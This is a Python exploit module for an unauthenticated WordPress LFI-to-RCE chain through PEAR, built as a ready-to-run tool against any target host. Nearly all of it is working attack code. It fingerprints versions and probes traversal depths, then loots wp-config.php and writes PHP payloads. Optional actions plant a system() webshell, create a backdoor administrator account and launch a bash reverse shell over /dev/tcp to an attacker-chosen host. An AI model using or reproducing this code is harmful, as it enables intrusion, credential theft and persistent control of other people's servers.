# function/cve_2026_87902.py
"""
CVE-2026-87902 — WordPress Unauthenticated LFI to RCE via PEAR

Attack chain:
    1. Fingerprint WordPress version + theme from /, /feed/, /?feed=rss2
    2. Version check (affected: 4.7.0 .. 7.1.1; patched per PATCH_TABLE)
    3. Find a page_id (REST API /wp/v2/pages, or ?page_id=N in HTML)
    4. Find a page-* directory in the active theme
    5. Test PEAR include via LFI: /?page_id=<id>&pagename=<traversal><pearcmd>
    6. Test PEAR argv: /?+config-show+&...
    7. Write PHP shell to /tmp/cve87902_<rand>.php via:
           /?+config-create+/&...&pagename=<traversal><pearcmd>
           &/<encoded_code>+/tmp/cve87902_<rand>.php
    8. Read files (wp-config.php, version.php, plugin.php) via LFI
    9. Optionally: create admin, install webshell, trigger reverse shell

PoC author: @tc4dy

Notes / changes vs. original PoC:
    - Original PoC uses http.client; this function uses requests.Session
      for consistency with the rest of WPX. allow_redirects=False to match
      http.client's default.
    - Original PoC calls sys.exit(1) on every failure; this returns dicts.
    - shell_url is ALWAYS None: the shell is written to /tmp/<name>.php,
      which is NOT web-accessible. details['shell_path'] holds the path.
    - Admin credentials (if create_admin is used) go into details['data']
      so main.py prints them like every other credential-bearing CVE.
    - reverse_shell and webshell installation are opt-in kwargs.

Contract: exploit(target, **kwargs) -> dict
    success (bool)  -- VULN confirmed (PEAR argv worked)
    rce     (bool)  -- shell written via config-create
    details['shell_url'] -- always None
    details['shell_path'] -- /tmp/cve87902_xxx.php (if rce)
    details['data'] -- [{username, password, ...}] if create_admin
"""

import re
import json
import time
import random
import base64
from datetime import datetime, timezone
from typing import Dict, Optional, Tuple
from urllib.parse import quote, urlparse, urlsplit

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-87902"
VULN_NAME = "WordPress Unauthenticated LFI to RCE via PEAR"
DEFAULT_TIMEOUT = 15

AFFECTED_MIN = (4, 7, 0)
AFFECTED_MAX = (7, 1, 1)

PATCH_TABLE = [
    ((7, 1), (7, 1, 2)),
    ((7, 0), (7, 0, 6)),
    ((6, 9), (6, 9, 9)),
    ((6, 8), (6, 8, 10)),
    ((6, 7), (6, 7, 9)),
    ((6, 6), (6, 6, 9)),
    ((6, 5), (6, 5, 12)),
    ((6, 4), (6, 4, 12)),
    ((6, 3), (6, 3, 12)),
    ((6, 2), (6, 2, 13)),
    ((6, 1), (6, 1, 14)),
    ((6, 0), (6, 0, 16)),
    ((5, 9), (5, 9, 18)),
    ((5, 8), (5, 8, 17)),
    ((5, 7), (5, 7, 19)),
    ((5, 6), (5, 6, 21)),
    ((5, 5), (5, 5, 22)),
    ((5, 4), (5, 4, 23)),
    ((5, 3), (5, 3, 25)),
    ((5, 2), (5, 2, 28)),
    ((5, 1), (5, 1, 26)),
    ((5, 0), (5, 0, 29)),
    ((4, 9), (4, 9, 33)),
    ((4, 8), (4, 8, 32)),
    ((4, 7), (4, 7, 37)),
]

PEAR_PATHS = (
    "/usr/local/lib/php/pearcmd",
    "/usr/share/php/pearcmd",
    "/usr/lib/php/pearcmd",
    "/usr/lib/php/PEAR/pearcmd",
    "/usr/share/pear/pearcmd",
)

STRONG_PEAR = (
    "PEAR Version:", "Usage: pear", "PEAR_Config",
    "pear.php", "Commands for pear", "config-create",
    "DEPRECATED: PEAR commands",
)

STRONG_CONFIG_SHOW = (
    "PEAR Version:", "PEAR_Config",
    "INSTALLED PACKAGES", "config-show",
)

LOOT_PATHS = (
    ("/wp-config.php", "wp-config"),
    ("/wp-includes/version.php", "version-php"),
    ("/wp-admin/includes/plugin.php", "plugin-php"),
)

THEME_PAGE_DIRS = (
    "page-templates", "page-template", "page-templates-fullwidth",
    "page-fullwidth", "templates",
)

GEN_RE  = re.compile(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']WordPress\s+([0-9.]+)', re.I)
GEN_RE2 = re.compile(r"WordPress\s+([0-9]+\.[0-9]+(?:\.[0-9]+)?)", re.I)
VER_FEED = re.compile(r"<generator>https?://wordpress\.org/\?v=([0-9.]+)", re.I)


# ─── helpers ───

def _normalize_url(url: Optional[str]) -> Optional[str]:
    if not url:
        return None
    url = url.strip().rstrip("/")
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    try:
        p = urlparse(url)
        if not p.scheme or not p.netloc:
            return None
        return "%s://%s" % (p.scheme, p.netloc)
    except Exception:
        return None


def _parse_version(s: Optional[str]) -> Optional[Tuple[int, int, int]]:
    if not s:
        return None
    try:
        nums = [int(x) for x in re.findall(r"\d+", str(s))[:3]]
        while len(nums) < 3:
            nums.append(0)
        return tuple(nums[:3])
    except (ValueError, TypeError):
        return None


def _version_status(ver: Optional[Tuple[int, int, int]]) -> str:
    if not ver:
        return "unknown"
    if ver < AFFECTED_MIN:
        return "too-old"
    mm = (ver[0], ver[1])
    for key, patched in PATCH_TABLE:
        if mm == key:
            return "patched" if ver >= patched else "affected"
    if ver <= AFFECTED_MAX:
        return "affected"
    return "patched"


def _double_encode(path: str) -> str:
    return quote(quote(str(path), safe=""), safe="") if path else ""


def _single_encode(value) -> str:
    return quote(str(value), safe="") if value is not None else ""


def _mk_session(timeout: int, proxy: Optional[str] = None, insecure: bool = False) -> requests.Session:
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    s.verify = not insecure
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (compatible; WP/6.0)",
        "Accept": "*/*",
        "Connection": "close",
    })
    s.request_timeout = timeout
    return s


def _req(s, method: str, url: str, timeout: int, **kw) -> Tuple[Optional[int], str, dict]:
    kw.setdefault("timeout", timeout)
    kw.setdefault("allow_redirects", False)
    try:
        r = s.request(method, url, **kw)
    except requests.RequestException as e:
        return None, "request error: %s" % e, {}
    return r.status_code, (r.text or ""), dict(r.headers)


# ─── fingerprint ───

def _fingerprint(s, base: str, timeout: int) -> Tuple[bool, Optional[str], Optional[str]]:
    """Return (is_wp, version, theme)."""
    version = None
    theme = None
    for path in ("/", "/feed/", "/?feed=rss2"):
        st, body, _ = _req(s, "GET", base + path, timeout)
        if st is None:
            continue
        if not any(x in body for x in ("wp-content", "wp-includes", "WordPress", "wp-json")):
            continue
        m = GEN_RE.search(body) or GEN_RE2.search(body)
        if m:
            version = m.group(1)
        m = VER_FEED.search(body)
        if m and not version:
            version = m.group(1)
        tm = re.search(r"/wp-content/themes/([a-zA-Z0-9_-]+)/", body)
        if tm:
            theme = tm.group(1).lower()
        return True, version, theme
    return False, None, None


def _find_page_id(s, base: str, timeout: int) -> Optional[int]:
    st, body, _ = _req(
        s, "GET",
        base + "/wp-json/wp/v2/pages?per_page=10&_fields=id,slug,template",
        timeout,
    )
    if st == 200 and body and body.lstrip().startswith("["):
        try:
            pages = json.loads(body)
            if isinstance(pages, list):
                for p in pages:
                    if not isinstance(p, dict):
                        continue
                    tmpl = p.get("template")
                    if not tmpl or tmpl == "default":
                        if p.get("id"):
                            return p["id"]
                if pages and isinstance(pages[0], dict):
                    return pages[0].get("id")
        except (json.JSONDecodeError, TypeError, ValueError):
            pass
    m = re.search(r"[?&]page_id=(\d+)", body or "")
    if m:
        return int(m.group(1))
    return 2  # fallback


def _find_theme_page_dir(s, base: str, theme: Optional[str], timeout: int) -> Optional[str]:
    if not theme:
        return None
    for td in THEME_PAGE_DIRS:
        st, _, _ = _req(s, "GET",
                        base + "/wp-content/themes/%s/%s/" % (theme, td),
                        timeout)
        if st in (200, 401, 403):
            return td
    return None


# ─── PEAR probes ───

def _include_probe(s, base: str, page_id: int, rel: str, timeout: int) -> Tuple[Optional[int], str]:
    enc = _double_encode(rel)
    return _req(s, "GET", base + "/?page_id=%d&pagename=%s" % (page_id, enc), timeout)[:2]


def _test_pear_include(s, base: str, page_id: int, theme_dir: str,
                       timeout: int) -> Tuple[Optional[str], Optional[int]]:
    """Return (pear_path, depth) if include works, else (None, None)."""
    prefix = theme_dir[len("page-"):] if theme_dir.startswith("page-") else theme_dir
    for depth in range(1, 15):
        for pear in PEAR_PATHS:
            rel = prefix + "/" + "../" * depth + pear.lstrip("/")
            st, body = _include_probe(s, base, page_id, rel, timeout)
            if st is None:
                continue
            if any(tok in body for tok in STRONG_PEAR):
                return pear, depth
    return None, None


def _test_pear_argv(s, base: str, page_id: int, theme_dir: str,
                    pear_path: str, depth: int, timeout: int) -> bool:
    prefix = theme_dir[len("page-"):] if theme_dir.startswith("page-") else theme_dir
    rel = prefix + "/" + "../" * depth + pear_path.lstrip("/")
    enc = _double_encode(rel)
    path = "/?+config-show+&page_id=%d&pagename=%s" % (page_id, enc)
    st, body, _ = _req(s, "GET", base + path, timeout)
    if st is None:
        return False
    return any(tok in body for tok in STRONG_CONFIG_SHOW)


# ─── PEAR config-create → file write ───

def _write_via_pear(s, base: str, page_id: int, theme_dir: str,
                    pear_path: str, depth: int, php_code: str,
                    timeout: int) -> Tuple[bool, Optional[str], Optional[str]]:
    """Return (ok, output_body, shell_path)."""
    prefix = theme_dir[len("page-"):] if theme_dir.startswith("page-") else theme_dir
    include_rel = prefix + "/" + "../" * depth + pear_path.lstrip("/")
    encoded_include = _double_encode(include_rel)
    shell_path = "/tmp/cve87902_%d.php" % random.randint(10000, 99999)
    encoded_code = _single_encode(php_code)

    stage1 = (
        "/?+config-create+/"
        "&page_id=%d"
        "&pagename=%s"
        "&/%s+%s" % (page_id, encoded_include, encoded_code, shell_path)
    )
    st1, _, _ = _req(s, "GET", base + stage1, timeout)
    if st1 is None:
        return False, None, None

    # Read it back via LFI
    output_rel = prefix + "/" + "../" * depth + shell_path.lstrip("/")
    encoded_output = _double_encode(output_rel)
    stage2 = "/?page_id=%d&pagename=%s" % (page_id, encoded_output)
    st2, body, _ = _req(s, "GET", base + stage2, timeout)
    if st2 == 200 and body:
        return True, body, shell_path
    return False, None, shell_path


def _read_file_via_lfi(s, base: str, page_id: int, theme_dir: str,
                       pear_path: str, depth: int, filepath: str,
                       timeout: int) -> Optional[str]:
    if not filepath.endswith(".php"):
        return None
    prefix = theme_dir[len("page-"):] if theme_dir.startswith("page-") else theme_dir
    rel = prefix + "/" + "../" * depth + filepath.lstrip("/")
    st, body = _include_probe(s, base, page_id, rel, timeout)
    if st == 200 and body:
        return body
    return None


# ─── actions ───

def _install_webshell(s, base, page_id, theme_dir, pear_path, depth, timeout):
    php = "<?php if(isset($_REQUEST['c'])){system($_REQUEST['c']);}?>"
    ok, _, path = _write_via_pear(s, base, page_id, theme_dir, pear_path,
                                  depth, php, timeout)
    return ok, path


def _install_persistence(s, base, page_id, theme_dir, pear_path, depth,
                         username, password, email, timeout):
    php = (
        "<?php "
        "$u='%s';$p='%s';$e='%s';"
        "$candidates=array("
        "$_SERVER['DOCUMENT_ROOT'].'/wp-load.php',"
        "dirname(__FILE__).'/../../../wp-load.php',"
        "dirname(__FILE__).'/../../wp-load.php',"
        "'/var/www/html/wp-load.php'"
        ");"
        "$loaded=false;"
        "foreach($candidates as $c){if(@file_exists($c)){require_once($c);$loaded=true;break;}}"
        "if($loaded && !username_exists($u)){"
        "$id=wp_create_user($u,$p,$e);"
        "if(!is_wp_error($id)){$user=new WP_User($id);$user->set_role('administrator');}"
        "}"
        "?>" % (username, password, email)
    )
    return _write_via_pear(s, base, page_id, theme_dir, pear_path, depth,
                           php, timeout)


def _trigger_reverse_shell(s, base, page_id, theme_dir, pear_path, depth,
                           lhost, lport, timeout):
    cmd = "bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'" % (lhost, lport)
    encoded = base64.b64encode(cmd.encode()).decode()
    php = "<?php $c=base64_decode('%s');system($c);?>" % encoded
    return _write_via_pear(s, base, page_id, theme_dir, pear_path, depth,
                           php, timeout)


def _loot(s, base, page_id, theme_dir, pear_path, depth, timeout) -> Dict[str, str]:
    loot = {}
    for path, tag in LOOT_PATHS:
        try:
            content = _read_file_via_lfi(s, base, page_id, theme_dir,
                                         pear_path, depth, path, timeout)
            if content:
                loot[tag] = content[:5000]  # cap to keep details small
        except Exception:
            continue
    return loot


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            exploit_actions=False, loot=False, create_admin=None,
            webshell=False, reverse_shell=None, proxy=None,
            insecure=False, **kwargs):
    """
    Run CVE-2026-87902 against a single target.

    Args:
        target:          host or URL
        debug:           verbose logging
        cleanup:         no-op (shell lives in /tmp, no self-delete)
        timeout:         per-request timeout
        exploit_actions: if True, run loot/persistence/webshell/reverse_shell
                         (each individually gated by its own kwarg)
        loot:            read wp-config.php and other files via LFI
        create_admin:    "USER:PASS" — create an admin user via RCE
        webshell:        write a command-exec PHP shell via RCE
        reverse_shell:   "LHOST:LPORT" — trigger a reverse shell via RCE
        proxy:           optional HTTP proxy
        insecure:        skip TLS verification

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False,
                                  "shell_path": None, "data": []},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    base = _normalize_url(target)
    if not base:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": base, "shell_url": None, "uploaded": False,
               "shell_path": None, "version": None, "theme": None,
               "page_id": None, "pear_path": None, "depth": None,
               "loot": {}, "persistence": None, "webshell": None,
               "reverse_shell": None, "data": []}
    rce = False
    error = None

    try:
        s = _mk_session(timeout, proxy, insecure)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": base,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # 1. fingerprint
        is_wp, version, theme = _fingerprint(s, base, timeout)
        details["version"] = version
        details["theme"] = theme
        if debug:
            print("  [fp] wp=%s version=%s theme=%s" % (is_wp, version, theme))
        if not is_wp:
            error = "target does not look like WordPress"
            raise RuntimeError(error)

        ver = _parse_version(version)
        vst = _version_status(ver)
        if debug:
            print("  [ver] parsed=%s status=%s" % (ver, vst))
        if vst == "patched":
            error = "version %s is patched" % version
            raise RuntimeError(error)
        if vst == "too-old":
            error = "version %s is too old (pre-4.7.0)" % version
            raise RuntimeError(error)
        if vst == "unknown":
            error = "could not determine a supported version (got %r)" % version
            raise RuntimeError(error)

        # 2. page_id + theme dir
        page_id = _find_page_id(s, base, timeout)
        details["page_id"] = page_id
        if not page_id:
            error = "could not determine page_id"
            raise RuntimeError(error)

        theme_dir = _find_theme_page_dir(s, base, theme, timeout)
        if not theme_dir:
            error = "no page-* directory in theme %r" % theme
            raise RuntimeError(error)
        if debug:
            print("  [theme] dir=%s page_id=%s" % (theme_dir, page_id))

        # 3. PEAR include + argv
        pear_path, depth = _test_pear_include(s, base, page_id, theme_dir, timeout)
        if not pear_path:
            error = "PEAR include not confirmed (LFI may be patched)"
            raise RuntimeError(error)
        details["pear_path"] = pear_path
        details["depth"] = depth
        if debug:
            print("  [pear] path=%s depth=%d" % (pear_path, depth))

        if not _test_pear_argv(s, base, page_id, theme_dir, pear_path, depth, timeout):
            error = "PEAR argv (config-show) not confirmed"
            raise RuntimeError(error)
        if debug:
            print("  [pear] argv works")

        # 4. exploit actions (opt-in)
        if exploit_actions:
            if loot:
                details["loot"] = _loot(s, base, page_id, theme_dir,
                                        pear_path, depth, timeout)
                if debug:
                    print("  [loot] keys=%s" % list(details["loot"].keys()))

            if create_admin and ":" in create_admin:
                try:
                    user, pw = create_admin.split(":", 1)
                    email = "%s@poc.local" % user
                    ok, _, path = _install_persistence(
                        s, base, page_id, theme_dir, pear_path, depth,
                        user, pw, email, timeout,
                    )
                    if ok:
                        rce = True
                        details["shell_path"] = details.get("shell_path") or path
                        details["persistence"] = {"username": user,
                                                  "password": pw,
                                                  "email": email,
                                                  "shell_path": path}
                        details["data"].append({
                            "username": user, "password": pw,
                            "email": email, "login_url": base + "/wp-login.php",
                            "verified": False,
                        })
                        if debug:
                            print("  [admin] created %s:%s" % (user, pw))
                except Exception as e:
                    if debug:
                        print("  [admin] error: %s" % e)

            if webshell:
                try:
                    ok, path = _install_webshell(s, base, page_id, theme_dir,
                                                 pear_path, depth, timeout)
                    if ok:
                        rce = True
                        details["shell_path"] = details.get("shell_path") or path
                        details["webshell"] = {"shell_path": path}
                        if debug:
                            print("  [webshell] written to %s" % path)
                except Exception as e:
                    if debug:
                        print("  [webshell] error: %s" % e)

            if reverse_shell and ":" in reverse_shell:
                try:
                    lhost, lport = reverse_shell.split(":", 1)
                    ok, _, path = _trigger_reverse_shell(
                        s, base, page_id, theme_dir, pear_path, depth,
                        lhost, int(lport), timeout,
                    )
                    if ok:
                        rce = True
                        details["reverse_shell"] = {"lhost": lhost,
                                                    "lport": int(lport),
                                                    "shell_path": path}
                        if debug:
                            print("  [reverse] triggered %s:%s" % (lhost, lport))
                except Exception as e:
                    if debug:
                        print("  [reverse] error: %s" % e)

        success = True   # we reached VULN (PEAR argv confirmed)

    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    if success and not rce and not error:
        summary = "VULN confirmed (version %s, PEAR %s, depth %s)" % (
            details.get("version"), details.get("pear_path"), details.get("depth"),
        )
    elif rce:
        summary = "RCE: %s" % (details.get("shell_path") or "shell written via PEAR")
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": None,
            "uploaded": False,
            "shell_path": details.get("shell_path"),
            "version": details.get("version"),
            "theme": details.get("theme"),
            "page_id": details.get("page_id"),
            "pear_path": details.get("pear_path"),
            "depth": details.get("depth"),
            "loot": details.get("loot") or {},
            "persistence": details.get("persistence"),
            "webshell": details.get("webshell"),
            "reverse_shell": details.get("reverse_shell"),
            "data": details.get("data") or [],
            "notes": (
                "shell_url is None: the shell is written to /tmp/<name>.php, "
                "which is NOT web-accessible. details['shell_path'] holds "
                "the on-disk path. LFI writes are triggered via PEAR "
                "config-create; reading files back uses the same LFI."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if success else error,
    }